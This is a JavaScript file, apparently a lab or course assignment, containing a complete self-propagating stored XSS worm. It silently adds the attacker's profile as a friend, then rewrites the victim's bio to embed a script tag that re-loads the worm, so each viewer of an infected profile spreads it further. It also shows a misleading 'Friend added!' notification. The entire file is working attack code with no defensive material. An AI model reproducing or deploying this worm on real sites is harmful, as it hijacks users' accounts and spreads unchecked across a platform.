// Silent Self-Propagating XSS Worm
// Works in background without redirecting user

(function() {
    console.log('🔇 Silent XSS Worm Activated');
    
    // 1. Add attacker as friend silently (using AJAX)
    fetch('/xss/add-friend/', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/x-www-form-urlencoded',
        },
        body: 'friend_id=4'  // Attacker's profile ID
    })
    .then(response => response.text())
    .then(data => {
        console.log('✅ Friend added silently:', data);
    })
    .catch(error => {
        console.error('❌ Error adding friend:', error);
    });
    
    // 2. Get current bio and inject worm silently
    setTimeout(() => {
        // Get current bio from the page
        const bioElement = document.querySelector('.bio div');
        const currentBio = bioElement ? bioElement.innerHTML : '';
        
        // Create worm payload
        const wormPayload = currentBio + 
            '<br><!-- INFECTED BY XSS WORM @ ' + new Date().toLocaleString() + ' -->' +
            '<br><script src="/static/xss_worm.js"></script>';
        
        // Update bio silently
        fetch('/xss/update-bio/', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/x-www-form-urlencoded',
            },
            body: 'bio=' + encodeURIComponent(wormPayload)
        })
        .then(response => response.text())
        .then(data => {
            console.log('✅ Bio updated silently');
        })
        .catch(error => {
            console.error('❌ Error updating bio:', error);
        });
        
    }, 1000);
    
    // Optional: Show a subtle notification (not required for assignment)
    setTimeout(() => {
        const notification = document.createElement('div');
        notification.innerHTML = '<div style="position:fixed;top:10px;right:10px;background:#ffcc00;padding:10px;border-radius:5px;z-index:9999;">✅ Friend added!</div>';
        document.body.appendChild(notification);
        setTimeout(() => notification.remove(), 2000);
    }, 1500);
    
    // Log details
    console.log('🎯 Silent XSS Worm Features:');
    console.log('1. Adds attacker as friend using AJAX (no redirect)');
    console.log('2. Updates bio using AJAX (no redirect)');
    console.log('3. Self-replicates silently');
    console.log('4. Leaves timestamp in bio for tracking');
})();